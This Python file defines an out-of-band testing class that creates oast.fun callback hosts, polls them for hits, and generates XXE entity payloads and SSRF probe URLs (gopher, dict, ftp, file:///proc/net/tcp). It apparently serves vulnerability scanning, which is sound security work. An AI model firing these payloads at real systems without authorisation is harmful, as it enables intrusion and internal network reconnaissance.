import requests, json, uuid, time, threading
from concurrent.futures import ThreadPoolExecutor


class OASTDetector:
    def __init__(self, domain="oast.fun", protocol="https"):
        self.unique_id = uuid.uuid4().hex[:12]
        self.oast_host = f"{self.unique_id}.{domain}"
        self.domain = domain
        self.protocol = protocol
        self.session = requests.Session()
        self.session.headers.update({"User-Agent": "OASTDetector/1.0"})
        self._poll_result = []
        self._poll_thread = None
        self._poll_done = threading.Event()

    def generate_callback_url(self):
        http_url = f"http://{self.oast_host}"
        https_url = f"https://{self.oast_host}"
        return {"http": http_url, "https": https_url}

    def poll_callbacks(self, timeout=30):
        try:
            url = f"https://{self.oast_host}/api/v1/events?poll={self.unique_id}"
            resp = self.session.get(url, timeout=timeout)
            if resp.status_code == 200:
                data = resp.json()
                events = []
                for entry in data if isinstance(data, list) else data.get("events", []):
                    events.append({
                        "timestamp": entry.get("timestamp", ""),
                        "method": entry.get("method", ""),
                        "path": entry.get("path", ""),
                        "ip": entry.get("ip", ""),
                    })
                return events
        except Exception:
            pass
        return []

    def start_async_poll(self, poll_delay=15, interval=5):
        self._poll_result = []
        self._poll_done.clear()

        def _poll_worker():
            time.sleep(poll_delay)
            max_attempts = 6
            for _ in range(max_attempts):
                if self._poll_done.is_set():
                    return
                callbacks = self.poll_callbacks(timeout=20)
                if callbacks:
                    self._poll_result.extend(callbacks)
                    return
                time.sleep(interval)

        self._poll_thread = threading.Thread(target=_poll_worker, daemon=True)
        self._poll_thread.start()
        return self._poll_thread

    def get_async_results(self, timeout=45):
        if self._poll_thread:
            self._poll_thread.join(timeout=timeout)
        self._poll_done.set()
        return self._poll_result

    def generate_xxe_payload(self, callback_url):
        direct = f"""<!DOCTYPE foo [<!ENTITY xxe SYSTEM "{callback_url}">]>
<foo>&xxe;</foo>"""
        blind = f"""<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "{callback_url}"> %xxe;]>"""
        return {"direct": direct, "blind": blind}

    def generate_ssrf_payload(self, callback_url):
        return [
            callback_url,
            callback_url.replace("http://", "gopher://"),
            callback_url.replace("http://", "dict://"),
            callback_url.replace("http://", "ftp://"),
            f"file:///proc/net/tcp",
        ]

    def verify_blind(self, results, poll_delay=10):
        try:
            time.sleep(poll_delay)
            callbacks = self.poll_callbacks(timeout=30)
            return len(callbacks) > 0
        except Exception:
            return False

    def cleanup(self):
        self._poll_done.set()
        try:
            url = f"https://{self.oast_host}/api/v1/events?poll={self.unique_id}"
            self.session.delete(url, timeout=10)
        except Exception:
            pass
